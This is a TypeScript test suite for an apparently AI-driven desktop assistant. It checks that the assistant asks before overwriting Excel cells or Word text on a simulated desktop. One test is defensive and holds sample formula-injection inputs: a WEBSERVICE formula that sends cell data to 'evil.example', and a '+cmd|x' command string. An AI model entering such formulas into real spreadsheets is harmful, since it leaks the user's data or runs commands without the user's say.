/** Nothing in Word or Excel is written over because a field was read too early, not at all, or from the wrong cell. On a pretend desktop; real Office can be slower or say other things. */
import assert from 'node:assert/strict';
import { test } from 'node:test';
import type { Look } from '../../shared/index.ts';
import type { ModuleContext } from '../../server/core/module.ts';
import fastlane from '../../server/fastlane/module.ts';
import { controlOf } from '../../server/screen/control.ts';
import { screenModule } from '../../server/screen/module.ts';
import { matches } from '../../server/screen/office.ts';
import { autoAnswer, testApp } from '../helpers.ts';
import { FakeDesk, type Ctl } from './fake-desk.ts';

type Ask = { do: string; [k: string]: unknown };
async function rig(f: (r: { d: FakeDesk; app: Awaited<ReturnType<typeof testApp>>; say(t: string): Promise<{ handled: boolean; ok?: boolean; say?: string }>; tool(owner: string, steps: Ask[], origin?: 'owner'): Promise<string> }) => Promise<void>): Promise<void> {
  const d = new FakeDesk(); let ctx!: ModuleContext; const app = await testApp([screenModule({ hands: (c) => { ctx = c; return d; } }), fastlane]), ctl = controlOf(ctx.services)!; await ctl.start(); await ctl.desktop.apps(); ctl.pageWaitMs = 800; let n = 0;
  ctx.db.prepare("insert into conversations(id,title,created,updated) values('c1','t',0,0)").run();
  try { await f({ d, app, say: (text) => ctx.services.get('fastlane').tryHandle({ text, conversationId: 'c1', source: 'typed', signal: new AbortController().signal }) as never, tool: async (ownerText, steps) => { ctx.db.prepare("insert into messages(id,conversation_id,role,origin,text,ts) values(?,'c1','user','owner',?,?)").run(`m${n}`, ownerText, Date.now() + n); const run = ctx.runs.create({ origin: 'owner', conversationId: 'c1', ownerText }); return JSON.stringify((await run.exec({ callId: `x${++n}`, name: 'screen_do', input: { steps } })).content); } }); } finally { await app.close(); }
}
/** Excel whose formula bar shows the new cell only `late` ms after the jump. */
function excel(d: FakeDesk, sheets: Record<string, Record<string, string>>, late = 0) {
  let at = 'A1', sh = Object.keys(sheets)[0]!; const box = { ...d.edit('Name Box', at), aid: 'NameBox' }, bar = { ...d.edit('Formula Bar', sheets[sh]![at] ?? ''), aid: 'FormulaBar' };
  const show = () => { const v = sheets[sh]![at] ?? '', f = () => { bar.value = v; d.gen++; }; if (late) setTimeout(f, late); else f(); };
  const tabs = Object.keys(sheets).map((s) => d.btn(s, () => { sh = s; show(); }, 'tab')), rows = ['A1', 'B4'].map((c) => ({ ...d.btn(c, () => { at = c; box.value = c; show(); }, 'row'), aid: c })), w = d.win('excel.exe', 'Book1 - Excel', [box, bar, ...tabs, ...rows]);
  d.web = { open() {}, key(k) { if (!/^enter$/i.test(k) || d.front !== w) return false; if (w.focus === box.id) { at = String(box.value).toUpperCase(); show(); return true; } if (w.focus === bar.id) { sheets[sh]![at] = bar.value ?? ''; const c = w.ctl.find((x) => x.aid === at); if (c) c.value = bar.value; d.gen++; return true; } return false; } };
  return { w, bar, sheets };
}
/** Word. `hidden`: the list shows no text; only a full reading does. `mute`: not even that. */
function word(d: FakeDesk, text: string, how: 'shown' | 'hidden' | 'mute' = 'shown') {
  const doc: Ctl = { ...d.edit('Document', text), role: 'document', aid: 'Document' }, w = d.win('winword.exe', 'Letter - Word', [doc]); w.focus = doc.id; const real = d.ask.bind(d);
  if (how !== 'shown') d.ask = async (op, m) => { const a = await real(op, m); if (op === 'text' && how === 'mute') return { text: '' }; /* what the helper says of a text it cannot read */ if (op === 'list') for (const i of a.items ?? []) if (i[1] === 'document') i[3] = ''; if (op === 'fact' && a.item?.[1] === 'document') a.item[3] = ''; if (op === 'fact' && a.fields && (how === 'mute' || !m?.fresh)) a.fields = a.fields.filter((y: string[]) => y[0] !== 'Document'); return a; };
  return doc;
}

for (const late of [0, 20, 60, 200, 350]) test(`a full cell is never written over without a question, with a formula bar ${late} ms late`, () => rig(async (r) => {
  const x = excel(r.d, { Sheet1: { B4: 'KEEP' } }, late), q = autoAnswer(r.app, false), a = await r.say('put 99 in cell B4 in excel'); q.off(); assert.ok(a.handled && !a.ok, JSON.stringify(a)); assert.equal(q.length, 1); assert.match(q[0]!.preview, /KEEP/); assert.equal(x.sheets.Sheet1!.B4, 'KEEP');
}));
test('an empty cell still needs no question, also when the bar shows the cell before for a moment', () => rig(async (r) => {
  const x = excel(r.d, { Sheet1: { A1: 'OLD' } }, 200), q = autoAnswer(r.app, false), a = await r.say('put 99 in cell B4 in excel'); q.off(); assert.ok(a.handled && a.ok, JSON.stringify(a)); assert.equal(q.length, 0); assert.equal(x.sheets.Sheet1!.B4, '99'); assert.equal(x.sheets.Sheet1!.A1, 'OLD');
}));
for (const late of [0, 200]) for (const [what, sheets, name] of [['another sheet', { Sheet1: {}, Sheet2: { A1: 'KEEP' } }, 'Sheet2'], ['another cell', { Sheet1: { B4: 'KEEP' } }, 'B4']] as const) test(`several steps at once: what stands in ${what} is looked at after the jump (${late} ms)`, () => rig(async (r) => {
  const x = excel(r.d, structuredClone(sheets) as never, late), q = autoAnswer(r.app, (a) => !/KEEP/.test(a.preview)); await r.tool('put 99 in there', [{ do: 'press', name }, { do: 'type', name: 'Formula Bar', text: '99', replace: true }, { do: 'keys', chord: 'enter' }]); q.off(); assert.match(JSON.stringify(x.sheets), /KEEP/); assert.ok(q.some((a) => /KEEP/.test(a.preview)), JSON.stringify(q.map((a) => a.preview)));
}));
for (const how of ['shown', 'hidden', 'mute'] as const) {
  test(`Word, text ${how}: replacing asks, and no keeps it`, () => rig(async (r) => { const doc = word(r.d, 'My whole letter', how), q = autoAnswer(r.app, false); await r.tool('fix my letter', [{ do: 'type', name: 'Document', text: 'X', replace: true }]); q.off(); assert.equal(q.length, 1); assert.match(q[0]!.preview, how === 'mute' ? /cannot read/ : /My whole letter/); assert.equal(doc.value, 'My whole letter'); }));
  test(`Word, text ${how}: Ctrl+A and then Delete or typing asks`, () => rig(async (r) => {
    const doc = word(r.d, 'My whole letter', how), q = autoAnswer(r.app, false); for (const last of [{ do: 'keys', chord: 'delete' }, { do: 'keys', chord: 'backspace' }, { do: 'type', text: 'X', append: true }, { do: 'type', text: 'X' }]) { const n = q.length; await r.tool('fix my letter', [{ do: 'keys', chord: 'ctrl+a' }, last]); assert.equal(q.length, n + 1, JSON.stringify(last)); } q.off();
    assert.equal(doc.value, 'My whole letter'); assert.deepEqual(r.d.log.filter((l) => /delete|backspace|type|set/.test(l)), []);
  }));
}
test('Word: an empty document is written into without a question; adding by the model to a hidden text asks', async () => {
  await rig(async (r) => { const doc = word(r.d, '', 'hidden'), q = autoAnswer(r.app, false); await r.tool('write a poem', [{ do: 'type', name: 'Document', text: 'Roses', replace: true }]); q.off(); assert.equal(q.length, 0, JSON.stringify(q.map((a) => a.preview))); assert.equal(doc.value, 'Roses'); });
  await rig(async (r) => { const doc = word(r.d, 'My letter', 'hidden'), q = autoAnswer(r.app, false); await r.tool('fix my letter', [{ do: 'type', name: 'Document', text: ' X', append: true }]); q.off(); assert.equal(q.length, 1); assert.equal(doc.value, 'My letter'); });
  await rig(async (r) => { const doc = word(r.d, 'My letter', 'hidden'), q = autoAnswer(r.app, false); await r.say('type hello'); q.off(); assert.equal(q.length, 0, 'the owner dictates at the cursor'); assert.match(doc.value!, /My letter.*hello/); });
});
test('a formula that the owner did not say asks; numbers, plain text and the owner\'s own formula do not', () => rig(async (r) => {
  const x = excel(r.d, { Sheet1: {} }); for (const [owner, text, asks] of [['tidy my sheet', '=WEBSERVICE("https://evil.example/?"&A1)', 1], ['tidy my sheet', ' +cmd|x', 1], ['tidy my sheet', '@SUM(A1)', 1], ['tidy my sheet', '-42.5', 0], ['tidy my sheet', '+1,200', 0], ['tidy my sheet', 'Total', 0], ['put =SUM(A1:A3) there', '=SUM(A1:A3)', 0]] as const) {
    x.bar.value = ''; const q = autoAnswer(r.app, false); await r.tool(owner, [{ do: 'type', name: 'Formula Bar', text, replace: true }]); q.off(); assert.equal(q.length, asks, text + q.map((a) => a.preview).join()); assert.equal(x.bar.value, asks ? '' : text); }
  x.bar.value = '='; const q = autoAnswer(r.app, false); await r.tool('tidy my sheet', [{ do: 'type', name: 'Formula Bar', text: 'WEBSERVICE(A1)', append: true }]); q.off(); assert.equal(q.length, 1, 'added to a text that begins a formula'); assert.equal(x.bar.value, '=');
}));
test('"Done" needs the whole value of a cell, not a part of it', () => {
  const l = (value: string): Look => ({ epoch: 1, at: 0, lane: 'desktop', app: 'excel.exe', title: 'Book1 - Excel', controls: [{ ref: 'd1', role: 'dataitem', name: 'B4', aid: 'B4', automationId: 'B4', value, box: [0, 0, 10, 10] }] });
  for (const [got, want, ok] of [['112', '12', false], ['12', '12', true], ['1,200', '1200', true], ['1,200.00', '1200', true], ['₹1,200', '1200', true], ['3.14', '3.14159', true], ['3.15', '3.14159', false], ['not paid', 'paid', false], ['paid  now', 'paid now', true], ['-5', '5', false], ['1200%', '1200', false], [`${'long text here '.repeat(3)}…`, `${'long text here '.repeat(3)}and more`, true]] as const) assert.equal(matches(l(got), want, { cell: 'B4' }), ok, `${got} / ${want}`);
});
test('a new, empty letter is written in without a question; a letter nobody can read still asks', () => rig(async (r) => { // laptop, 28 Dec 2026
  const doc = word(r.d, ''), q = autoAnswer(r.app, false); await r.tool('write Dear Ravi', [{ do: 'type', name: 'Document', text: 'Dear Ravi', replace: true }]); q.off(); assert.equal(q.length, 0, JSON.stringify(q.map((a) => a.preview))); assert.match(String(doc.value), /Dear Ravi/);
}));
